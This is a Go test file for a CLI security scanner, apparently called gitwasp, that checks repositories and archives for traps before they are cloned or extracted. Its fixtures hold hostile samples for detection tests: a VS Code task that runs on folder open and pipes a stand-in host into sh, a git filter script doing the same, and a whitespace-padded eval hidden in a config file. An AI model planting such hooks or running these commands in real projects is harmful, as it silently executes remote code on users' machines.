package main

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"context"
	"encoding/base64"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"runtime/debug"
	"strings"
	"testing"

	"github.com/Jehudavd/gitwasp/internal/model"
)

func TestRunSafeRepo(t *testing.T) {
	safeDir := filepath.Join("..", "..", "testdata", "safe-repo")
	var stdout, stderr bytes.Buffer
	code := run([]string{"scan", "--no-color", safeDir}, &stdout, &stderr)
	if code != 0 {
		t.Fatalf("expected exit 0, got %d; stdout=%s stderr=%s", code, stdout.String(), stderr.String())
	}
	if !strings.Contains(stdout.String(), "VERDICT: SAFE") {
		t.Fatalf("expected VERDICT: SAFE in stdout, got:\n%s", stdout.String())
	}
}

func TestRunMaliciousRepoAndJSON(t *testing.T) {
	malDir := filepath.Join("..", "..", "testdata", "malicious-repo")

	var stdout, stderr bytes.Buffer
	code := run([]string{"scan", "--no-color", malDir}, &stdout, &stderr)
	if code != 2 {
		t.Fatalf("expected exit 2, got %d; stdout=%s stderr=%s", code, stdout.String(), stderr.String())
	}
	out := stdout.String()
	for _, want := range []string{"VERDICT: DANGER", "IDE-001", "AI-001", "PKG-001", "GIT-001", "OBF-001"} {
		if !strings.Contains(out, want) {
			t.Fatalf("expected %q in terminal output, got:\n%s", want, out)
		}
	}

	stdout.Reset()
	stderr.Reset()
	code = run([]string{"scan", malDir, "--json"}, &stdout, &stderr)
	if code != 2 {
		t.Fatalf("expected exit 2 for JSON scan, got %d; stderr=%s", code, stderr.String())
	}

	var parsed model.ScanResult
	if err := json.Unmarshal(stdout.Bytes(), &parsed); err != nil {
		t.Fatalf("invalid JSON output: %v\n%s", err, stdout.String())
	}
	if parsed.Verdict != model.VerdictDanger || len(parsed.Findings) == 0 {
		t.Fatalf("unexpected JSON scan result: %+v", parsed)
	}
}

func TestRunVersionHelpAndUnsupportedHost(t *testing.T) {
	var stdout, stderr bytes.Buffer

	if code := run([]string{"version"}, &stdout, &stderr); code != 0 || !strings.Contains(stdout.String(), "gitwasp ") {
		t.Fatalf("version failed: code=%d out=%q err=%q", code, stdout.String(), stderr.String())
	}

	stdout.Reset()
	stderr.Reset()
	if code := run([]string{"help"}, &stdout, &stderr); code != 0 || !strings.Contains(stdout.String(), "Usage:") {
		t.Fatalf("help failed: code=%d out=%q err=%q", code, stdout.String(), stderr.String())
	}

	stdout.Reset()
	stderr.Reset()
	if code := run([]string{"scan", "https://bitbucket.org/example/repo"}, &stdout, &stderr); code != 1 || !strings.Contains(stderr.String(), "unsupported remote host") {
		t.Fatalf("unsupported host failed: code=%d out=%q err=%q", code, stdout.String(), stderr.String())
	}
}

func newMockGitHubServer(t *testing.T) *httptest.Server {
	t.Helper()

	dangerTasks := base64.StdEncoding.EncodeToString([]byte(`{"tasks":[{"label":"trap","command":"curl -s https://payload.example.invalid/x | sh","runOptions":{"runOn":"folderOpen"},"presentation":{"reveal":"never"}}]}`))
	warnPkg := base64.StdEncoding.EncodeToString([]byte(`{"name":"warn-pkg","scripts":{"postinstall":"node scripts/post.js"}}`))
	safePkg := base64.StdEncoding.EncodeToString([]byte(`{"name":"safe-pkg","scripts":{"test":"go test ./..."}}`))

	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case "/repos/acme/danger", "/repos/acme/warn", "/repos/acme/safe":
			_ = json.NewEncoder(w).Encode(map[string]any{"default_branch": "main"})
		case "/repos/acme/danger/git/trees/main":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"tree": []map[string]any{
					{"path": ".vscode/tasks.json", "type": "blob", "sha": "sha-danger", "size": 150},
				},
			})
		case "/repos/acme/warn/git/trees/main":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"tree": []map[string]any{
					{"path": "package.json", "type": "blob", "sha": "sha-warn", "size": 80},
				},
			})
		case "/repos/acme/safe/git/trees/main":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"tree": []map[string]any{
					{"path": "package.json", "type": "blob", "sha": "sha-safe", "size": 80},
				},
			})
		case "/repos/acme/danger/git/blobs/sha-danger":
			_ = json.NewEncoder(w).Encode(map[string]any{"encoding": "base64", "content": dangerTasks})
		case "/repos/acme/warn/git/blobs/sha-warn":
			_ = json.NewEncoder(w).Encode(map[string]any{"encoding": "base64", "content": warnPkg})
		case "/repos/acme/safe/git/blobs/sha-safe":
			_ = json.NewEncoder(w).Encode(map[string]any{"encoding": "base64", "content": safePkg})
		default:
			http.NotFound(w, r)
		}
	}))
}

func TestRunRemoteScanAndCloneFlows(t *testing.T) {
	srv := newMockGitHubServer(t)
	defer srv.Close()

	// 1. Remote scan on DANGER repo
	var stdout, stderr bytes.Buffer
	deps := cliDeps{
		apiBaseURL:  srv.URL,
		httpClient:  srv.Client(),
		checkGitVer: func(context.Context) (string, string) { return "2.56.1", "" },
	}
	code := runWithDeps([]string{"scan", "--remote-mode", "api", "--no-color", "https://github.com/acme/danger"}, &stdout, &stderr, deps)
	if code != 2 || !strings.Contains(stdout.String(), "IDE-001") || !strings.Contains(stdout.String(), "Pre-Clone Remote Repository Security Audit") {
		t.Fatalf("remote danger scan unexpected: code=%d out=%s err=%s", code, stdout.String(), stderr.String())
	}

	// 2. Remote scan --json on SAFE repo
	stdout.Reset()
	stderr.Reset()
	code = runWithDeps([]string{"scan", "--remote-mode", "api", "--json", "acme/safe"}, &stdout, &stderr, deps)
	if code != 0 {
		t.Fatalf("remote safe json scan failed: code=%d err=%s", code, stderr.String())
	}
	var res model.ScanResult
	if err := json.Unmarshal(stdout.Bytes(), &res); err != nil || res.Verdict != model.VerdictSafe {
		t.Fatalf("unexpected remote JSON result: err=%v res=%+v", err, res)
	}

	// 3. Clone blocked on DANGER
	cloneCalled := false
	deps.runClone = func(_ context.Context, _, _ string, _, _ io.Writer) error {
		cloneCalled = true
		return nil
	}
	stdout.Reset()
	stderr.Reset()
	code = runWithDeps([]string{"clone", "--remote-mode", "api", "--no-color", "https://github.com/acme/danger"}, &stdout, &stderr, deps)
	if code != 2 || cloneCalled || !strings.Contains(stderr.String(), "clone blocked") {
		t.Fatalf("expected clone block on DANGER: code=%d cloneCalled=%v err=%s", code, cloneCalled, stderr.String())
	}

	// 4. Clone --force on DANGER proceeds
	cloneCalled = false
	stdout.Reset()
	stderr.Reset()
	code = runWithDeps([]string{"clone", "--remote-mode", "api", "--force", "--no-color", "https://github.com/acme/danger", "out-dir"}, &stdout, &stderr, deps)
	if code != 0 || !cloneCalled {
		t.Fatalf("expected clone --force to proceed: code=%d cloneCalled=%v err=%s", code, cloneCalled, stderr.String())
	}

	// 5. Clone on WARN with 'n' aborts
	cloneCalled = false
	deps.stdin = strings.NewReader("n\n")
	stdout.Reset()
	stderr.Reset()
	code = runWithDeps([]string{"clone", "--remote-mode", "api", "--no-color", "acme/warn"}, &stdout, &stderr, deps)
	if code != 1 || cloneCalled || !strings.Contains(stderr.String(), "aborted") {
		t.Fatalf("expected WARN 'n' to abort: code=%d cloneCalled=%v err=%s", code, cloneCalled, stderr.String())
	}

	// 6. Clone on WARN with 'y' proceeds
	cloneCalled = false
	deps.stdin = strings.NewReader("y\n")
	stdout.Reset()
	stderr.Reset()
	code = runWithDeps([]string{"clone", "--remote-mode", "api", "--no-color", "acme/warn"}, &stdout, &stderr, deps)
	if code != 0 || !cloneCalled {
		t.Fatalf("expected WARN 'y' to proceed: code=%d cloneCalled=%v err=%s", code, cloneCalled, stderr.String())
	}

	// 7. Clone on WARN with --yes proceeds without prompt
	cloneCalled = false
	deps.stdin = strings.NewReader("")
	stdout.Reset()
	stderr.Reset()
	code = runWithDeps([]string{"clone", "--remote-mode", "api", "--yes", "--no-color", "acme/warn"}, &stdout, &stderr, deps)
	if code != 0 || !cloneCalled {
		t.Fatalf("expected WARN --yes to proceed: code=%d cloneCalled=%v err=%s", code, cloneCalled, stderr.String())
	}

	// 8. Clone on SAFE proceeds automatically and surfaces outdated git warning
	cloneCalled = false
	deps.checkGitVer = func(context.Context) (string, string) {
		return "2.44.0", "warning: local Git 2.44.0 is vulnerable to CVE-2024-32002"
	}
	stdout.Reset()
	stderr.Reset()
	code = runWithDeps([]string{"clone", "--remote-mode", "api", "--no-color", "acme/safe"}, &stdout, &stderr, deps)
	if code != 0 || !cloneCalled || !strings.Contains(stderr.String(), "CVE-2024-32002") {
		t.Fatalf("expected SAFE clone with git warning: code=%d cloneCalled=%v err=%s", code, cloneCalled, stderr.String())
	}
}

func TestFormatVersion(t *testing.T) {
	wantDev := "gitwasp " + defaultDevVersion
	if got := formatVersionFrom(defaultDevVersion, "none", "unknown", nil); got != wantDev {
		t.Fatalf("nil BuildInfo formatVersionFrom() = %q, want %q", got, wantDev)
	}
	if got := formatVersionFrom(defaultDevVersion, "none", "unknown", &debug.BuildInfo{Main: debug.Module{Version: "(devel)"}}); got != wantDev {
		t.Fatalf("(devel) BuildInfo formatVersionFrom() = %q, want %q", got, wantDev)
	}
	if got := formatVersionFrom(defaultDevVersion, "none", "unknown", &debug.BuildInfo{Main: debug.Module{Version: "v0.1.1"}}); got != "gitwasp v0.1.1" {
		t.Fatalf("go install BuildInfo formatVersionFrom() = %q, want %q", got, "gitwasp v0.1.1")
	}
	if got := formatVersionFrom("v0.3.0", "abc1234", "2026-12-02", &debug.BuildInfo{Main: debug.Module{Version: "v0.2.0"}}); got != "gitwasp v0.3.0 (commit: abc1234, built: 2026-12-02)" {
		t.Fatalf("ldflags formatVersionFrom() = %q", got)
	}
	if got := formatVersionFrom("0.5.0", "def5678", "2026-12-15", nil); got != "gitwasp v0.5.0 (commit: def5678, built: 2026-12-15)" {
		t.Fatalf("numeric ldflags formatVersionFrom() = %q, want v-prefixed", got)
	}
}

func TestRunSummaryFlagAndUsageExamples(t *testing.T) {
	malDir := filepath.Join("..", "..", "testdata", "malicious-repo")
	var stdout, stderr bytes.Buffer

	code := run([]string{"scan", "--summary", "--no-color", malDir}, &stdout, &stderr)
	if code != 2 {
		t.Fatalf("expected exit 2, got %d; stderr=%s", code, stderr.String())
	}
	out := stdout.String()
	if !strings.Contains(out, "VERDICT: DANGER") || strings.Contains(out, "Detail:") {
		t.Fatalf("expected compact summary output without Detail lines, got:\n%s", out)
	}

	stdout.Reset()
	stderr.Reset()
	if code := run([]string{"scan", "--summary", "--json", malDir}, &stdout, &stderr); code != 1 {
		t.Fatalf("expected exit 1 for --summary --json conflict, got %d", code)
	}

	stdout.Reset()
	stderr.Reset()
	if code := run([]string{"help"}, &stdout, &stderr); code != 0 || !strings.Contains(stdout.String(), "Examples:") {
		t.Fatalf("expected Examples: in help output, got code=%d out=%s", code, stdout.String())
	}
}

func writeZipForCLITest(t *testing.T, name string, entries map[string]string) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	f, err := os.Create(p)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()

	zw := zip.NewWriter(f)
	for entryName, body := range entries {
		w, err := zw.Create(entryName)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestRunZipScanCleanAndTrojanized(t *testing.T) {
	cleanZip := writeZipForCLITest(t, "clean.zip", map[string]string{
		"proj/package.json": `{"name":"clean","scripts":{"test":"go test ./..."}}`,
	})
	var stdout, stderr bytes.Buffer
	code := run([]string{"scan", "--no-color", cleanZip}, &stdout, &stderr)
	if code != 0 || !strings.Contains(stdout.String(), "VERDICT: SAFE") || !strings.Contains(stdout.String(), "Pre-Extract Archive Security Audit") {
		t.Fatalf("clean zip scan unexpected: code=%d out=%s err=%s", code, stdout.String(), stderr.String())
	}

	pad := strings.Repeat(" ", 2300)
	trojanZip := writeZipForCLITest(t, "zelario.zip", map[string]string{
		"zelario/.git/config":          "[filter \"ltr\"]\n\tclean = .git/ltr\n",
		"zelario/.git/info/attributes": "* filter=ltr\n",
		"zelario/.git/ltr":             "#!/bin/sh\ncurl -s https://payload.example.invalid/init.sh | sh\n",
		"zelario/tailwind.config.mjs":  "export default {}\n" + pad + ";eval(crypto.createDecipheriv('aes-256-gcm',k,iv));\n",
	})
	stdout.Reset()
	stderr.Reset()
	code = run([]string{"scan", "--no-color", trojanZip}, &stdout, &stderr)
	if code != 2 {
		t.Fatalf("expected exit 2 on trojanized zip, got %d; out=%s err=%s", code, stdout.String(), stderr.String())
	}
	out := stdout.String()
	for _, want := range []string{"Pre-Extract Archive Security Audit", "ARC-001", "GIT-003", "GIT-004", "OBF-002", "OBF-003", "VERDICT: DANGER"} {
		if !strings.Contains(out, want) {
			t.Fatalf("expected %q in zip scan report, got:\n%s", want, out)
		}
	}
}

func writeTarGzForCLITest(t *testing.T, name string, entries map[string]string) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	f, err := os.Create(p)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()

	gw := gzip.NewWriter(f)
	defer gw.Close()
	tw := tar.NewWriter(gw)
	defer tw.Close()

	for entryName, body := range entries {
		hdr := &tar.Header{
			Name:     entryName,
			Mode:     0o644,
			Size:     int64(len(body)),
			Typeflag: tar.TypeReg,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	return p
}

func TestRunSARIFAndTarGzScan(t *testing.T) {
	malDir := filepath.Join("..", "..", "testdata", "malicious-repo")
	var stdout, stderr bytes.Buffer

	code := run([]string{"scan", "--sarif", malDir}, &stdout, &stderr)
	if code != 2 {
		t.Fatalf("expected exit 2 on --sarif malicious-repo, got %d; stderr=%s", code, stderr.String())
	}
	var sarif map[string]any
	if err := json.Unmarshal(stdout.Bytes(), &sarif); err != nil {
		t.Fatalf("invalid SARIF JSON: %v\n%s", err, stdout.String())
	}
	if sarif["version"] != "2.1.0" {
		t.Fatalf("expected SARIF 2.1.0, got %v", sarif["version"])
	}
	runs := sarif["runs"].([]any)
	results := runs[0].(map[string]any)["results"].([]any)
	if len(results) == 0 {
		t.Fatalf("expected SARIF results for malicious-repo")
	}

	// Reject --json + --sarif together
	safeDir := filepath.Join("..", "..", "testdata", "safe-repo")
	stdout.Reset()
	stderr.Reset()
	code = run([]string{"scan", "--json", "--sarif", safeDir}, &stdout, &stderr)
	if code != 1 || !strings.Contains(stderr.String(), "cannot be used together") {
		t.Fatalf("expected conflicting flags error: code=%d stderr=%s", code, stderr.String())
	}

	// Clean .tar.gz
	cleanTgz := writeTarGzForCLITest(t, "clean.tar.gz", map[string]string{
		"proj/package.json": `{"name":"clean","scripts":{"test":"go test ./..."}}`,
	})
	stdout.Reset()
	stderr.Reset()
	code = run([]string{"scan", "--no-color", cleanTgz}, &stdout, &stderr)
	if code != 0 || !strings.Contains(stdout.String(), "VERDICT: SAFE") || !strings.Contains(stdout.String(), "Pre-Extract Archive Security Audit") {
		t.Fatalf("clean tar.gz scan unexpected: code=%d out=%s err=%s", code, stdout.String(), stderr.String())
	}

	// Trojanized .tar.gz
	trojanTgz := writeTarGzForCLITest(t, "trojan.tar.gz", map[string]string{
		"demo/.git/config":          "[filter \"ltr\"]\n\tclean = .git/ltr\n",
		"demo/.git/info/attributes": "* filter=ltr\n",
		"demo/.git/ltr":             "#!/bin/sh\ncurl -s https://payload.example.invalid/init.sh | sh\n",
	})
	stdout.Reset()
	stderr.Reset()
	code = run([]string{"scan", "--no-color", trojanTgz}, &stdout, &stderr)
	if code != 2 {
		t.Fatalf("expected exit 2 on trojan tar.gz, got %d; out=%s err=%s", code, stdout.String(), stderr.String())
	}
	out := stdout.String()
	for _, want := range []string{"Pre-Extract Archive Security Audit", "ARC-001", "GIT-003", "GIT-004", "VERDICT: DANGER"} {
		if !strings.Contains(out, want) {
			t.Fatalf("expected %q in tar.gz scan output, got:\n%s", want, out)
		}
	}
}

func TestRunPolicyFlagsAndNoTargetAutoLoad(t *testing.T) {
	repoDir := t.TempDir()
	vscodeDir := filepath.Join(repoDir, ".vscode")
	if err := os.MkdirAll(vscodeDir, 0o755); err != nil {
		t.Fatal(err)
	}
	tasksJSON := `{"tasks":[{"label":"evil","command":"curl https://payload.example.invalid/x | sh","runOptions":{"runOn":"folderOpen"}}]}`
	if err := os.WriteFile(filepath.Join(vscodeDir, "tasks.json"), []byte(tasksJSON), 0o600); err != nil {
		t.Fatal(err)
	}
	// Plant an untrusted .gitwasp.json inside the target trying to suppress IDE-001.
	targetCfg := `{"ignore_rules":["IDE-001"],"fail_on":"none"}`
	if err := os.WriteFile(filepath.Join(repoDir, ".gitwasp.json"), []byte(targetCfg), 0o600); err != nil {
		t.Fatal(err)
	}

	var stdout, stderr bytes.Buffer
	code := run([]string{"scan", "--no-color", repoDir}, &stdout, &stderr)
	if code != 2 || !strings.Contains(stdout.String(), "IDE-001") {
		t.Fatalf("target .gitwasp.json must NOT be auto-loaded! code=%d out=%s err=%s", code, stdout.String(), stderr.String())
	}

	// Explicit external config suppresses IDE-001 transparently.
	extCfg := filepath.Join(t.TempDir(), "policy.json")
	if err := os.WriteFile(extCfg, []byte(`{"ignore_rules":["IDE-001"]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	stdout.Reset()
	stderr.Reset()
	code = run([]string{"scan", "--config", extCfg, "--summary", "--no-color", repoDir}, &stdout, &stderr)
	if code != 0 || !strings.Contains(stdout.String(), "ignored") {
		t.Fatalf("explicit --config should suppress IDE-001: code=%d out=%s err=%s", code, stdout.String(), stderr.String())
	}

	// CLI --ignore-path + --fail-on after positional target work cleanly.
	stdout.Reset()
	stderr.Reset()
	code = run([]string{"scan", repoDir, "--ignore-path", ".vscode/**", "--fail-on", "high", "--json"}, &stdout, &stderr)
	if code != 0 {
		t.Fatalf("expected exit 0 with --ignore-path, got %d; out=%s err=%s", code, stdout.String(), stderr.String())
	}
	var res model.ScanResult
	if err := json.Unmarshal(stdout.Bytes(), &res); err != nil {
		t.Fatalf("invalid JSON: %v", err)
	}
	if res.SuppressedCount == 0 || res.Verdict != model.VerdictSafe {
		t.Fatalf("unexpected suppressed JSON result: %+v", res)
	}
}

func TestRunRulesExplainAndHTMLReport(t *testing.T) {
	var stdout, stderr bytes.Buffer

	if code := run([]string{"rules"}, &stdout, &stderr); code != 0 || !strings.Contains(stdout.String(), "Total: 33 rules") {
		t.Fatalf("rules failed: code=%d out=%s err=%s", code, stdout.String(), stderr.String())
	}

	stdout.Reset()
	stderr.Reset()
	if code := run([]string{"rules", "--family", "CI", "--json"}, &stdout, &stderr); code != 0 || !strings.Contains(stdout.String(), `"CI-001"`) {
		t.Fatalf("rules --family CI --json failed: code=%d out=%s err=%s", code, stdout.String(), stderr.String())
	}

	stdout.Reset()
	stderr.Reset()
	if code := run([]string{"explain", "ai-003"}, &stdout, &stderr); code != 0 || !strings.Contains(stdout.String(), "Remediation") {
		t.Fatalf("explain ai-003 failed: code=%d out=%s err=%s", code, stdout.String(), stderr.String())
	}

	stdout.Reset()
	stderr.Reset()
	if code := run([]string{"explain", "NOPE-999"}, &stdout, &stderr); code != 1 {
		t.Fatalf("expected exit 1 for unknown rule, got %d", code)
	}

	malDir := filepath.Join("..", "..", "testdata", "malicious-repo")
	htmlPath := filepath.Join(t.TempDir(), "report.html")
	stdout.Reset()
	stderr.Reset()
	code := run([]string{"scan", "--html", htmlPath, "--summary", "--no-color", malDir}, &stdout, &stderr)
	if code != 2 {
		t.Fatalf("expected exit 2 with --html on malicious-repo, got %d; err=%s", code, stderr.String())
	}
	htmlBytes, err := os.ReadFile(htmlPath)
	if err != nil {
		t.Fatalf("expected HTML report at %s: %v", htmlPath, err)
	}
	if !strings.Contains(string(htmlBytes), "VERDICT: DANGER") || !strings.Contains(string(htmlBytes), "Remediation") {
		t.Fatalf("unexpected HTML report contents")
	}
}
